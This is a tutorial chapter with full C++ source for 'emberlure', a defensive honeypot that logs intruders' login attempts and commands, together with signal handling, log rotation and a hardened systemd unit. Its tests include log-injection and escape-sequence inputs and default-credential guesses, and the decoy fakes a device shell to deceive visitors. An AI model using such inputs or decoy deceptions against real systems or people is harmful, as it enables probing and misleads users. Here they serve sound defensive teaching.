---
title: "F2.4: For weeks"
group: "Level 2: Running (emberlure)"
summary: Turn the decoy into a service - stop without losing a line, survive a full disk and too many open files, keep an eye on yourself, and lock it into a small box.
decks: [cpp]
labs: [linux-networking]
tags: [cpp, networking, operations, secure-coding]
---
## What you'll build

emberlure now writes to a file, finishes its conversations when it's told to stop, and says at the end how it went:

```text
$ emberlure 127.0.0.1 2323 8080 visits.jsonl &
$ kill %1
$ tail -1 visits.jsonl
{"time":"2026-12-25T21:42:13Z","visit":0,"event":"stopped","visits":"500","refused":"500","passwords":"0","commands":"0","tasks":"1","lost lines":"0"}
```

## What you'll learn

- Signals, and why a handler may do almost nothing
- Stopping in order, with a limit
- Files that can't grow for ever, and what to do when the disk is full
- A service that has nothing to steal, even if somebody breaks it

## Break it: the last lines

How do you stop a server? With `kill`, or by switching off the computer, which does the same to every program. Here's a journal, as you'd first write it:

```cpp
#include <chrono>
#include <fstream>
#include <thread>

int main(int, char** argv) {
    std::ofstream journal(argv[1]);
    for (int i = 1; i <= 3; i++) journal << "visit " << i << "\n";
    std::this_thread::sleep_for(std::chrono::seconds(60));   // waiting for the next visitor
}
```

```text
$ ./journal visits.txt &
$ kill %1
$ wc -c visits.txt
0 visits.txt
```

Three visits, and the file is **empty**. `std::ofstream` collects its output in memory and writes it when there's enough. `kill` sends `SIGTERM`, and that ends the program at once, without destructors. It's always the last lines that are missing, and those are the ones that you want to read when something went wrong.

And there's a second way to die slowly. A program may only have a certain number of files and connections open. What happens in our server from F2.3 when that number is reached? We allowed 15 and sent 20 visitors. For 3.5 seconds, nothing happened on the outside. But the program had used 3.46 seconds of the processor.

`accept` fails, because no more connections are allowed. The visitor stays in front of the door, so `poll` reports at once that somebody is there. And so on, as fast as the processor can. Nobody gets in, nobody can leave more quickly, and the fan gets loud.

## Step 1: a signal is a visitor

A signal can arrive at any time, in the middle of `malloc` or `println`. If the handler calls the same function, the program may block itself for ever. So there's only a short list of functions that a handler may call, and `write` is one of them:

```cpp
// A signal can arrive between any two steps of the program, so the handler only writes a byte into a pipe.
// For the loop, that's a visitor like any other.
std::atomic<int> signal_pipe = -1;
static_assert(std::atomic<int>::is_always_lock_free);

void on_signal(int) {
    const int before = errno;
    const char byte = 's';
    if (::write(signal_pipe, &byte, 1) < 0) {
        // The pipe is full of signals already, and one is enough.
    }
    errno = before;
}
```

It writes a byte into a pipe. The other end of the pipe is an id like every other, and a coroutine waits for it:

```cpp
Task<> stop_on_signal(Loop& loop, int signals, std::vector<int> listeners, bool& stopping) {
    co_await loop.ready(signals, Want::read);
    stopping = true;
    loop.finish_by(loop.net().now() + std::chrono::seconds(5), listeners);
}
```

From here on, we're back in normal code, where everything is allowed. This trick is old and is called the **self-pipe**.

Look at the parameters. `listeners` comes by value, and `loop` and `stopping` as references: both live in `main`, longer than the loop's tasks. You now know why you have to check that each time.

## Step 2: stop in order

```cpp
void Loop::finish_by(Time limit, std::span<const int> ids) {
    limit_ = limit;
    for (Ready* waiter : waiting_) {
        waiter->until_ = std::ranges::contains(ids, waiter->id_) ? Time::min() : std::min(waiter->until_, limit);
    }
}
```

Nobody new comes in: whoever waits at the door goes on at once and hears "time's up", so `welcome` ends. Everybody else gets five more seconds, whatever their own limit was. No conversation has to know about it, because each one already knows what to do when the time runs out. This is the reward for having **one** way of waiting, back in F2.2.

`main` then turns the loop until everybody has left, and writes the last line.

## Step 3: too full

When `accept` says that nothing more can be opened, `welcome` waits for a second:

```cpp
if (visitor.status == Status::closed) co_await loop_.sleep(1s);          // no more files: trying again at once would not help
```

With this line, the same 20 visitors cost so little time that it was shown as 0. **When something fails, and you try again at once, it fails again.** Wait a moment first.

## Step 4: a journal that can't fill the disk

```cpp
void Diary::write(std::string_view line) {
    if (file_ >= 0 && size_ > 0 && size_ + line.size() > limit_) turn_page();
    if (file_ < 0 && !open()) {
        lost_++;
        return;
    }
    const ssize_t written = ::write(file_, line.data(), line.size());
    if (written > 0) size_ += static_cast<std::uint64_t>(written);
    if (written == static_cast<ssize_t>(line.size())) return;
    lost_++;
    // Half a line would spoil the next one too. If this fails as well, the reader has to skip a line.
    if (written > 0 && ::ftruncate(file_, static_cast<off_t>(size_) - written) == 0) size_ -= static_cast<std::uint64_t>(written);
}
```

- **One `write` per line**, without a buffer in between. After `write`, the line is with the system, and the end of our program can't take it away any more. (A power cut can. For that you'd need `fsync`, and a decoy doesn't.)
- **At 10 MB, a new file begins**, and there are never more than five. So the journal can't take more than 50 MB, whatever happens.
- **A full disk is no reason to stop.** The line is counted as lost, and the next one is tried again. The number is in the report, so you find out.
- **Half a line is taken back.** Otherwise the next one would be stuck to it, and both would be unreadable.

```cpp
// There are passwords in it, so only the owner may read it. O_NOFOLLOW: a link in this place would be a trap.
file_ = ::open(path_.c_str(), O_WRONLY | O_APPEND | O_CREAT | O_CLOEXEC | O_NOFOLLOW, 0600);
```

`0600` means that only the owner may read it. `O_NOFOLLOW` refuses a link. If somebody could put a link to another file in this place, we'd write into that one.

## Step 5: how are you?

```cpp
void sum_up(std::string_view event, const Loop& loop, const Lure& lure, Diary& journal) {
    const Counts& counts = lure.counts();
    journal.note(0, event, {{"visits", std::to_string(counts.visits)}, {"refused", std::to_string(counts.refused)},
                            {"passwords", std::to_string(counts.passwords)}, {"commands", std::to_string(counts.commands)},
                            {"tasks", std::to_string(loop.tasks())}, {"lost lines", std::to_string(journal.lost())}});
}
```

Every hour, the program writes down how it's doing. That isn't only for the numbers. When you find no visits for three days, there are two explanations: nobody came, or the program is broken. The line "still here" tells them apart. **If a program has to report that something happens, it also has to report that it's alive.**

`tasks` should go up and down with the visitors. If it only ever goes up, something gets lost, and you'll see it weeks before the memory is full.

## Step 6: a small box

We've been careful, and there can still be a mistake in the program. So think about it the other way round: somebody has found a hole and can run whatever they want **inside of emberlure**. What do they get? On Linux, systemd can make sure that it's next to nothing:

```ini
# A user that only exists while this runs, and that owns nothing but its own folder
DynamicUser=yes
StateDirectory=emberlure
UMask=0077

# If somebody finds a hole in emberlure anyway, there's nothing to find behind it
NoNewPrivileges=yes
CapabilityBoundingSet=
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
ProtectProc=invisible
RestrictAddressFamilies=AF_INET AF_INET6
RestrictNamespaces=yes
MemoryDenyWriteExecute=yes
SystemCallFilter=@system-service
SystemCallFilter=~connect
MemoryMax=64M
TasksMax=4
```

- `DynamicUser`: a user that owns nothing, and that doesn't exist when the service isn't running
- `ProtectSystem=strict`: all files are read-only, except for its own folder
- `SystemCallFilter=~connect`: the system refuses to call anybody. That's what we saw with `strace`, and now it's a rule
- `MemoryMax`: if we've overlooked something that grows, it hits this wall, and not the rest of the computer

`systemd-analyze security` gives a service a number between 0 and 10 for how much it could do. Without settings, a service gets more than 9. This one gets 2.0.

> [!PITFALL]
> The unit listens on `0.0.0.0`, for the whole network. Before you start it: is this network yours, or do you have permission? Does the network's owner know that there's a decoy? Is there anything else on this computer that's worth something? If you're not sure about one of these, stay with `127.0.0.1`. We checked the file with `systemd-analyze`, but haven't let the service run on a machine for weeks.

## Step 7: test it

`test_finish` lets one visitor in, says "stop" after 10 seconds, and checks that everything is over at exactly 15 seconds, and that a visitor at second 11 doesn't get in. `test_diary` writes a hundred lines into tiny files, checks each for whole lines, and tries it with a link and with `/dev/full`, a file that's always full.

```text
$ ctest --test-dir build
1/3 Test #1: core .............................   Passed    0.73 sec
2/3 Test #2: diary ............................   Passed    0.03 sec
3/3 Test #3: shape ............................   Passed    0.00 sec
100% tests passed, 0 tests failed out of 3
```

## Practice

**1.** Why does the handler save `errno` and put it back?

:::answer
The signal can arrive between a failed `read` and the line that looks at `errno`. If `write` in the handler changes it, the program sees the wrong reason, for example "pipe is full" in place of "nothing to read yet". Such a bug shows up once in a million times. The handler has to leave everything as it was.
:::

**2.** What happens when somebody sends `kill` ten thousand times?

:::answer
The pipe takes a few thousand bytes, and then `write` fails, because it doesn't wait. That's fine, since one byte is enough. If the pipe could block, the handler would wait for the loop, and the loop couldn't go on, because the handler is running.
:::

**3.** The computer is switched off. systemd sends `SIGTERM` and kills the program after 90 seconds if it's still there. Why do we stop after five?

:::answer
Then there's plenty of room before somebody ends us by force, and shutting down the computer doesn't take long. The visitors here don't lose anything. For a shop, you'd choose a longer time, so that a payment can finish. But there's always a limit, because one visitor who stays would otherwise decide when your computer may go off.
:::

## The files

:::solution CMakeLists.txt
```cmake
cmake_minimum_required(VERSION 3.25)
project(emberlure VERSION 1.0.0 LANGUAGES CXX)

set(CMAKE_CXX_STANDARD 23)
set(CMAKE_CXX_STANDARD_REQUIRED ON)
set(CMAKE_CXX_EXTENSIONS OFF)
set(CMAKE_POSITION_INDEPENDENT_CODE ON)
if(NOT CMAKE_BUILD_TYPE)
  set(CMAKE_BUILD_TYPE Release CACHE STRING "Kind of build" FORCE)
endif()

set(SANITIZE "" CACHE STRING "Sanitizers for test builds, such as address,undefined")
option(STRICT "Treat warnings as errors" OFF)

add_library(flags INTERFACE)
target_compile_options(flags INTERFACE -Wall -Wextra -Wpedantic -Wshadow -Wconversion $<$<BOOL:${STRICT}>:-Werror>)
target_compile_definitions(flags INTERFACE _GLIBCXX_ASSERTIONS _LIBCPP_HARDENING_MODE=_LIBCPP_HARDENING_MODE_FAST)
target_include_directories(flags INTERFACE ${CMAKE_SOURCE_DIR})
if(SANITIZE)
  target_compile_options(flags INTERFACE -fsanitize=${SANITIZE} -fno-sanitize-recover=all)
  target_link_options(flags INTERFACE -fsanitize=${SANITIZE})
else()
  target_compile_options(flags INTERFACE -U_FORTIFY_SOURCE -D_FORTIFY_SOURCE=3 -fstack-protector-strong)
endif()

# core knows no sockets, files or clocks. net has the real ones. The program puts them together.
add_library(core STATIC core/loop.cpp core/connection.cpp core/journal.cpp core/telnet.cpp core/shell.cpp core/lure.cpp)
target_link_libraries(core PUBLIC flags)
add_library(net STATIC net/real.cpp net/date.cpp net/diary.cpp)
target_link_libraries(net PUBLIC core)
add_executable(emberlure app/main.cpp)
target_link_libraries(emberlure PRIVATE core net)
install(TARGETS emberlure)

enable_testing()
add_executable(test_core tests/test_core.cpp)
target_link_libraries(test_core PRIVATE core)
add_test(NAME core COMMAND test_core)
add_executable(test_diary tests/test_diary.cpp)
target_link_libraries(test_diary PRIVATE net)
add_test(NAME diary COMMAND test_diary)
add_test(NAME shape COMMAND bash ${CMAKE_SOURCE_DIR}/tests/shape.sh ${CMAKE_SOURCE_DIR})
```
:::

:::solution core/loop.hpp and core/loop.cpp
```cpp
// loop.hpp - runs many tasks in one thread, and wakes each one when it can go on
#ifndef CORE_LOOP_HPP
#define CORE_LOOP_HPP

#include <algorithm>
#include <coroutine>
#include <cstddef>
#include <list>
#include <span>
#include <vector>

#include "core/net.hpp"
#include "core/task.hpp"

class Loop {
public:
    explicit Loop(Net& net) : net_(net) {}
    Loop(const Loop&) = delete;
    Loop& operator=(const Loop&) = delete;

    // co_await loop.ready(id, Want::read)          waits until id can be read
    // co_await loop.ready(id, Want::read, until)   the same, but false if the time runs out first
    class Ready {
    public:
        Ready(Loop& loop, int id, Want want, Time until) : loop_(loop), id_(id), want_(want), until_(until) {}
        Ready(const Ready&) = delete;
        Ready& operator=(const Ready&) = delete;
        ~Ready() {
            if (listed_) loop_.forget(this);                 // the task is destroyed while it waits
        }

        bool await_ready() const noexcept { return false; }
        void await_suspend(std::coroutine_handle<> task) {
            task_ = task;
            listed_ = true;
            loop_.waiting_.push_back(this);
        }
        bool await_resume() const noexcept { return ready_; }

    private:
        friend class Loop;
        Loop& loop_;
        int id_;
        Want want_;
        Time until_;
        bool ready_ = false;
        std::coroutine_handle<> task_;
        bool listed_ = false;                                // is the loop holding a pointer to this?
    };

    Ready ready(int id, Want want, Time until = never) { return Ready(*this, id, want, std::min(until, limit_)); }
    Ready sleep(Time length) { return ready(-1, Want::read, net_.now() + length); }

    // From now on, nobody waits any longer than this. Whoever waits for id doesn't wait at all.
    void finish_by(Time limit, std::span<const int> ids);

    // Runs the task until it's done. The loop owns it from now on.
    void spawn(Task<> task);
    void clear() noexcept { tasks_.clear(); }                // ends all tasks, wherever they are waiting
    std::size_t tasks() const { return tasks_.size(); }

    void turn();                                             // waits for something to happen, and deals with it
    void run() {                                             // until there's nothing left to do
        while (!tasks_.empty()) turn();
    }

    Net& net() { return net_; }

private:
    void forget(const Ready* waiter) noexcept;
    void sweep();

    Net& net_;
    Time limit_ = never;
    std::vector<Ready*> waiting_;                            // the objects live inside of the tasks
    std::vector<Ready*> due_;                                // about to go on
    std::list<Task<>> tasks_;                                // last, so that the tasks go first: they still say forget()
};

#endif
```

```cpp
// loop.cpp
#include "core/loop.hpp"

#include <algorithm>
#include <utility>

void Loop::spawn(Task<> task) {
    tasks_.push_back(std::move(task));
    tasks_.back().start();
}

void Loop::turn() {
    std::vector<Interest> interests;
    interests.reserve(waiting_.size());
    Time first = never;
    for (const Ready* waiter : waiting_) {
        interests.push_back({waiter->id_, waiter->want_, false});
        first = std::min(first, waiter->until_);
    }
    if (!interests.empty()) net_.wait(interests, first);
    const Time now = net_.now();

    // First decide who goes on, then let them. A task that goes on may start to wait again at once.
    std::vector<Ready*> still_waiting;
    for (std::size_t i = 0; i < waiting_.size(); i++) {
        const bool late = waiting_[i]->until_ <= now;        // counts even if there would be something to read
        waiting_[i]->ready_ = interests[i].ready && !late;
        (interests[i].ready || late ? due_ : still_waiting).push_back(waiting_[i]);
    }
    waiting_ = std::move(still_waiting);
    std::ranges::reverse(due_);                              // so that who came first is at the end, and goes first
    while (!due_.empty()) {
        Ready* const next = due_.back();
        due_.pop_back();
        next->listed_ = false;
        next->task_.resume();
    }
    sweep();
}

void Loop::finish_by(Time limit, std::span<const int> ids) {
    limit_ = limit;
    for (Ready* waiter : waiting_) {
        waiter->until_ = std::ranges::contains(ids, waiter->id_) ? Time::min() : std::min(waiter->until_, limit);
    }
}

void Loop::forget(const Ready* waiter) noexcept {
    std::erase(waiting_, waiter);
    std::erase(due_, waiter);
}

// Removes the tasks that are done, and passes on what they threw.
void Loop::sweep() {
    for (auto task = tasks_.begin(); task != tasks_.end();) {
        if (!task->done()) {
            ++task;
            continue;
        }
        const Task<> finished = std::move(*task);
        task = tasks_.erase(task);
        finished.check();
    }
}
```
:::

:::solution core/lure.hpp and core/lure.cpp
```cpp
// lure.hpp - what visitors see, and what gets written down about them
#ifndef CORE_LURE_HPP
#define CORE_LURE_HPP

#include <cstddef>
#include <cstdint>
#include <map>
#include <string>

#include "core/connection.hpp"
#include "core/journal.hpp"
#include "core/loop.hpp"
#include "core/net.hpp"
#include "core/task.hpp"

struct Limits {
    Time visit = std::chrono::minutes(3);                    // for a whole visit, however busy it is
    std::size_t visitors = 500;                              // at the same time
    std::size_t per_address = 5;
};

struct Counts {
    std::uint64_t visits = 0;
    std::uint64_t refused = 0;
    std::uint64_t passwords = 0;
    std::uint64_t commands = 0;
};

class Lure {
public:
    Lure(Loop& loop, Journal& journal, Limits limits) : loop_(loop), journal_(journal), limits_(limits) {}
    Lure(const Lure&) = delete;
    Lure& operator=(const Lure&) = delete;
    ~Lure() { loop_.clear(); }                               // the visits use this object, so they have to end first

    // Takes visitors from this listener until the loop is told to finish.
    enum class Kind { terminal, web };
    Task<> welcome(int listener, Kind kind);

    const Counts& counts() const { return counts_; }

private:
    // One visitor's place. Gives it back when the visit ends, in whatever way.
    class Seat {
    public:
        Seat(Lure& lure, std::string address);
        Seat(const Seat&) = delete;
        Seat& operator=(const Seat&) = delete;
        ~Seat();
        bool granted() const { return granted_; }

    private:
        Lure& lure_;
        std::string address_;
        bool granted_ = false;
    };

    // Coroutines take their parameters by value: the caller's variables may be gone when they go on.
    Task<> visit(Visitor visitor, Kind kind);
    Task<> terminal(Connection& line, std::uint64_t number);
    Task<> web(Connection& line, std::uint64_t number);

    Loop& loop_;
    Journal& journal_;
    Limits limits_;
    std::map<std::string, std::size_t> open_;                // visitors per address
    std::size_t seats_ = 0;
    Counts counts_;
};

#endif
```

```cpp
// lure.cpp
#include "core/lure.hpp"

#include <chrono>
#include <optional>
#include <utility>

#include "core/connection.hpp"
#include "core/shell.hpp"
#include "core/telnet.hpp"

using namespace std::chrono_literals;

Lure::Seat::Seat(Lure& lure, std::string address) : lure_(lure), address_(std::move(address)) {
    if (lure_.seats_ >= lure_.limits_.visitors) return;
    std::size_t& open = lure_.open_[address_];
    if (open >= lure_.limits_.per_address) return;
    open++;
    lure_.seats_++;
    granted_ = true;
}

Lure::Seat::~Seat() {
    if (!granted_) return;
    lure_.seats_--;
    const auto it = lure_.open_.find(address_);
    if (--it->second == 0) lure_.open_.erase(it);            // or the map would remember everybody who was ever here
}

Task<> Lure::welcome(int listener, Kind kind) {
    while (co_await loop_.ready(listener, Want::read)) {
        Visitor visitor = loop_.net().accept(listener);
        if (visitor.status == Status::ok) loop_.spawn(visit(std::move(visitor), kind));
        if (visitor.status == Status::closed) co_await loop_.sleep(1s);          // no more files: trying again at once would not help
    }
}

Task<> Lure::visit(Visitor visitor, Kind kind) {
    Connection line(loop_, visitor.id, loop_.net().now() + limits_.visit);
    const Seat seat(*this, visitor.address);
    if (!seat.granted()) {
        counts_.refused++;                                   // only a number, or a flood would fill the disk
        co_return;
    }
    const std::uint64_t number = ++counts_.visits;
    journal_.note(number, "came", {{"address", visitor.address}, {"to", kind == Kind::web ? "web" : "terminal"}});
    if (kind == Kind::web) co_await web(line, number);
    else co_await terminal(line, number);
    journal_.note(number, "left", {});
}

Task<> Lure::terminal(Connection& line, std::uint64_t number) {
    // The second password is always right. Whoever guesses believes in luck.
    for (int tries = 1; tries <= 2; tries++) {
        if (!co_await line.send("cam-gw-02 login: ")) co_return;
        const std::optional<std::string> name = co_await line.line();
        if (!name || !co_await line.send(std::string(hide_typing) + "Password: ")) co_return;
        const std::optional<std::string> password = co_await line.line();
        if (!password) co_return;
        counts_.passwords++;
        journal_.note(number, "password", {{"name", *name}, {"password", *password}});
        co_await line.pause(tries == 1 ? 2s : 200ms);
        if (!co_await line.send(std::string(show_typing) + (tries == 1 ? "\r\nLogin incorrect\r\n" : "\r\n\r\nBusyBox v1.24.1 built-in shell (ash)\r\n"))) co_return;
    }
    while (co_await line.send("~ # ")) {
        const std::optional<std::string> command = co_await line.line();
        if (!command) co_return;
        counts_.commands++;
        journal_.note(number, "command", {{"text", *command}});
        const Answer reply = answer(*command);
        for (const std::string& link : reply.links) journal_.note(number, "link", {{"to", link}});
        if (!reply.links.empty()) co_await line.pause(3s);   // a download that fails takes its time
        std::string text;
        for (const char c : reply.text) text += c == '\n' ? std::string("\r\n") : std::string(1, c);
        if (reply.leave || (!text.empty() && !co_await line.send(std::move(text)))) co_return;
    }
}

Task<> Lure::web(Connection& line, std::uint64_t number) {
    constexpr int max_headers = 50;
    const std::optional<std::string> request = co_await line.line();
    if (!request) co_return;
    std::string agent;
    for (int i = 0; i < max_headers; i++) {
        const std::optional<std::string> header = co_await line.line();
        if (!header) co_return;
        if (header->empty()) break;
        if (header->starts_with("User-Agent: ")) agent = header->substr(12);
    }
    journal_.note(number, "request", {{"text", *request}, {"agent", agent}});
    const std::string page = "<html><title>cam-gw-02</title><body>401 Unauthorized</body></html>\n";
    co_await line.send("HTTP/1.1 401 Unauthorized\r\nServer: GoAhead-Webs\r\nWWW-Authenticate: Basic realm=\"cam-gw-02\"\r\n"
                       "Content-Type: text/html\r\nContent-Length: " + std::to_string(page.size()) + "\r\nConnection: close\r\n\r\n" + page);
}
```
:::

:::solution net/diary.hpp and net/diary.cpp
```cpp
// diary.hpp - the journal in a file that can't grow for ever
#ifndef NET_DIARY_HPP
#define NET_DIARY_HPP

#include <cstdint>
#include <string>

#include "core/journal.hpp"

class Diary : public Journal {
public:
    // At limit bytes, path becomes path.1, path.1 becomes path.2, and path.4 is thrown away.
    Diary(std::string path, std::uint64_t limit);
    ~Diary() override;

    std::uint64_t lost() const { return lost_; }             // lines that couldn't be written

protected:
    std::string date() override;
    void write(std::string_view line) override;

private:
    bool open();
    void turn_page();

    std::string path_;
    std::uint64_t limit_;
    std::uint64_t size_ = 0;
    std::uint64_t lost_ = 0;
    int file_ = -1;
};

#endif
```

```cpp
// diary.cpp
#include "net/diary.hpp"

#include <cerrno>
#include <cstdio>
#include <fcntl.h>
#include <sys/stat.h>
#include <system_error>
#include <unistd.h>
#include <utility>

#include "net/date.hpp"

namespace {

constexpr int old_ones = 4;

}  // namespace

Diary::Diary(std::string path, std::uint64_t limit) : path_(std::move(path)), limit_(limit) {
    if (!open()) throw std::system_error(errno, std::generic_category(), path_);
}

Diary::~Diary() {
    if (file_ >= 0) ::close(file_);
}

bool Diary::open() {
    // There are passwords in it, so only the owner may read it. O_NOFOLLOW: a link in this place would be a trap.
    file_ = ::open(path_.c_str(), O_WRONLY | O_APPEND | O_CREAT | O_CLOEXEC | O_NOFOLLOW, 0600);
    if (file_ < 0) return false;
    struct stat about {};
    size_ = ::fstat(file_, &about) == 0 ? static_cast<std::uint64_t>(about.st_size) : 0;
    return true;
}

void Diary::turn_page() {
    ::close(std::exchange(file_, -1));
    for (int i = old_ones; i > 0; i--) {
        const std::string from = i == 1 ? path_ : path_ + "." + std::to_string(i - 1);
        std::rename(from.c_str(), (path_ + "." + std::to_string(i)).c_str());    // fails if there aren't that many yet
    }
}

std::string Diary::date() { return utc_now(); }

void Diary::write(std::string_view line) {
    if (file_ >= 0 && size_ > 0 && size_ + line.size() > limit_) turn_page();
    if (file_ < 0 && !open()) {
        lost_++;
        return;
    }
    const ssize_t written = ::write(file_, line.data(), line.size());
    if (written > 0) size_ += static_cast<std::uint64_t>(written);
    if (written == static_cast<ssize_t>(line.size())) return;
    lost_++;
    // Half a line would spoil the next one too. If this fails as well, the reader has to skip a line.
    if (written > 0 && ::ftruncate(file_, static_cast<off_t>(size_) - written) == 0) size_ -= static_cast<std::uint64_t>(written);
}
```
:::

:::solution app/main.cpp
```cpp
// main.cpp - the command line
#include <array>
#include <atomic>
#include <cerrno>
#include <chrono>
#include <csignal>
#include <cstdio>
#include <exception>
#include <fcntl.h>
#include <print>
#include <string>
#include <string_view>
#include <system_error>
#include <unistd.h>
#include <vector>

#include "core/lure.hpp"
#include "net/diary.hpp"
#include "net/real.hpp"

namespace {

// A signal can arrive between any two steps of the program, so the handler only writes a byte into a pipe.
// For the loop, that's a visitor like any other.
std::atomic<int> signal_pipe = -1;
static_assert(std::atomic<int>::is_always_lock_free);

void on_signal(int) {
    const int before = errno;
    const char byte = 's';
    if (::write(signal_pipe, &byte, 1) < 0) {
        // The pipe is full of signals already, and one is enough.
    }
    errno = before;
}

int catch_signals() {
    std::array<int, 2> ends{};
    if (::pipe(ends.data()) != 0) throw std::system_error(errno, std::generic_category(), "pipe");
    for (const int end : ends) {
        ::fcntl(end, F_SETFL, O_NONBLOCK);
        ::fcntl(end, F_SETFD, FD_CLOEXEC);
    }
    signal_pipe = ends[1];
    std::signal(SIGTERM, on_signal);
    std::signal(SIGINT, on_signal);
    return ends[0];
}

Task<> stop_on_signal(Loop& loop, int signals, std::vector<int> listeners, bool& stopping) {
    co_await loop.ready(signals, Want::read);
    stopping = true;
    loop.finish_by(loop.net().now() + std::chrono::seconds(5), listeners);
}

void sum_up(std::string_view event, const Loop& loop, const Lure& lure, Diary& journal) {
    const Counts& counts = lure.counts();
    journal.note(0, event, {{"visits", std::to_string(counts.visits)}, {"refused", std::to_string(counts.refused)},
                            {"passwords", std::to_string(counts.passwords)}, {"commands", std::to_string(counts.commands)},
                            {"tasks", std::to_string(loop.tasks())}, {"lost lines", std::to_string(journal.lost())}});
}

Task<> report(Loop& loop, const Lure& lure, Diary& journal) {
    while (true) {
        co_await loop.sleep(std::chrono::hours(1));
        sum_up("still here", loop, lure, journal);
    }
}

}  // namespace

int main(int argc, char** argv) {
    const std::vector<std::string> words(argv + (argc > 0 ? 1 : 0), argv + argc);
    if (words.size() != 4) {
        std::println(stderr, "usage: emberlure ADDRESS TERMINAL-PORT WEB-PORT JOURNAL        such as 127.0.0.1 2323 8080 visits.jsonl");
        return 2;
    }
    std::signal(SIGPIPE, SIG_IGN);                           // writing to somebody who hung up is no reason to die
    try {
        RealNet net;
        Loop loop(net);
        Diary journal(words[3], 10'000'000);
        bool stopping = false;
        Lure lure(loop, journal, Limits{});
        const int terminal = net.listen(words[0], words[1]);
        const int web = net.listen(words[0], words[2]);
        loop.spawn(lure.welcome(terminal, Lure::Kind::terminal));
        loop.spawn(lure.welcome(web, Lure::Kind::web));
        loop.spawn(report(loop, lure, journal));
        loop.spawn(stop_on_signal(loop, catch_signals(), {terminal, web}, stopping));
        std::println(stderr, "waiting for visitors");
        while (!stopping || loop.tasks() > 1) loop.turn();   // one is left at the end: the report, which never stops
        sum_up("stopped", loop, lure, journal);
        return 0;
    } catch (const std::exception& problem) {
        std::println(stderr, "emberlure: {}", problem.what());
        return 2;
    }
}
```
:::

:::solution tools/emberlure.service
```ini
[Unit]
Description=emberlure, a decoy that writes down who tries the door
After=network-online.target
Wants=network-online.target

[Service]
ExecStart=/usr/local/bin/emberlure 0.0.0.0 2323 8080 /var/lib/emberlure/visits.jsonl
Restart=always
RestartSec=5

# A user that only exists while this runs, and that owns nothing but its own folder
DynamicUser=yes
StateDirectory=emberlure
UMask=0077

# If somebody finds a hole in emberlure anyway, there's nothing to find behind it
NoNewPrivileges=yes
CapabilityBoundingSet=
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
ProtectProc=invisible
RestrictAddressFamilies=AF_INET AF_INET6
RestrictNamespaces=yes
MemoryDenyWriteExecute=yes
SystemCallFilter=@system-service
SystemCallFilter=~connect
MemoryMax=64M
TasksMax=4

[Install]
WantedBy=multi-user.target
```
:::

:::solution tests/test_core.cpp
```cpp
// test_core.cpp
#include <chrono>
#include <stdexcept>
#include <string>

#include "core/lure.hpp"
#include "core/shell.hpp"
#include "core/telnet.hpp"
#include "tests/check.hpp"
#include "tests/sim.hpp"

using namespace std::chrono_literals;

namespace {

Task<int> number(int value) { co_return value; }

Task<long> sum(int count) {
    long total = 0;
    for (int i = 0; i < count; i++) total += co_await number(1);
    co_return total;
}

Task<> failing() {
    co_await number(1);
    throw std::runtime_error("oh no");
}

Task<> catches(bool& caught) {
    try {
        co_await failing();
    } catch (const std::runtime_error&) {
        caught = true;
    }
}

#ifdef __clang__
constexpr int many = 300'000;                                // no stack is deep enough for that many calls
#else
constexpr int many = 1'000;                                  // GCC only keeps the stack flat with -O2 and without sanitizers
#endif

Task<> store(long& where) { where = co_await sum(many); }

void test_tasks() {
    SimNet net({});
    Loop loop(net);
    long total = 0;
    bool caught = false;
    loop.spawn(store(total));
    loop.spawn(catches(caught));
    loop.run();
    check(total == many && caught);

    bool passed_on = false;
    loop.spawn(failing());
    try {
        loop.run();
    } catch (const std::runtime_error&) {
        passed_on = true;
    }
    check(passed_on && loop.tasks() == 0);
}

// Lets the guests in until nothing happens any more. The door itself is a task that never ends.
void run(SimNet& net, Notes& notes) {
    Loop loop(net);
    Lure lure(loop, notes, Limits{});
    loop.spawn(lure.welcome(0, Lure::Kind::terminal));
    loop.spawn(lure.welcome(1, Lure::Kind::web));
    try {
        while (true) loop.turn();
    } catch (const std::logic_error&) {
        // Everybody has left.
    }
}

void test_visits() {
    // One says nothing for a minute, and the other one doesn't have to wait for that.
    SimNet net({{.comes = 0ms, .leaves = 60s}, {.comes = 1s, .says = {{2s, "root\r\nadmin\r\n"}, {5s, "ro"}, {6s, "ot\r\n1234\r\n"}}, .leaves = 20s}});
    Notes notes;
    run(net, notes);
    check(notes.text.contains(R"("event":"password","name":"root","password":"admin"})"));
    check(notes.text.contains(R"("name":"root","password":"1234"})"));
    check(net.guests[1].closed <= 20s && net.guests[0].closed == 60s);
    check(count(net.guests[1].heard, "Login incorrect") == 1 && net.guests[1].heard.ends_with("~ # "));
    check(count(notes.text, R"("came")") == 2 && count(notes.text, R"("left")") == 2);

    // Somebody sends a line without an end, and somebody else a name that wants to be a line of its own.
    SimNet strange({{.says = {{0ms, std::string(100'000, 'x')}}}, {.says = {{0ms, "a\"}{\n\x1b[2J\n"}}, .leaves = 9s}});
    Notes strange_notes;
    run(strange, strange_notes);
    check(strange.guests[0].closed == 0ms);
    check(strange_notes.text.contains(R"("name":"a\"}{","password":"\u001b[2J"})"));
}

void test_limits() {
    // One byte per second for ever, a flood without a break, and somebody who never reads the answers
    std::vector<std::pair<Time, std::string>> drops;
    for (int i = 0; i < 1000; i++) drops.emplace_back(i * 1s, "x");
    std::string flood;
    for (int i = 0; i < 100'000; i++) flood += "a\n";
    SimNet net({{.address = "192.0.2.1", .says = drops}, {.address = "192.0.2.2", .says = {{0s, flood}}}, {.address = "192.0.2.3", .room = 3}});
    Notes notes;
    run(net, notes);
    for (const Guest& guest : net.guests) check(guest.closed <= 180s);

    std::vector<Guest> crowd(50);                            // all from one address
    crowd[49].address = "192.0.2.9";
    SimNet busy(crowd);
    Notes busy_notes;
    run(busy, busy_notes);
    check(count(busy_notes.text, "\"came\"") == 6 && busy_notes.text.contains("192.0.2.9"));
    for (const Guest& guest : busy.guests) check(guest.closed <= 180s);
}

void test_telnet() {
    const std::string sent = "ro\xff\xfd\x01ot\xff\xfa\x18\x01xy\xff\xff\xff\xf0\r\n\xff\xff!";
    for (std::size_t cut = 0; cut <= sent.size(); cut++) {   // wherever the network cuts it
        Telnet telnet;
        std::string text = telnet.clean(sent.substr(0, cut));
        text += telnet.clean(sent.substr(cut));
        check(text == "root\r\n\xff!");
    }
}

void test_shell() {
    check(answer("whoami").text == "root\n");
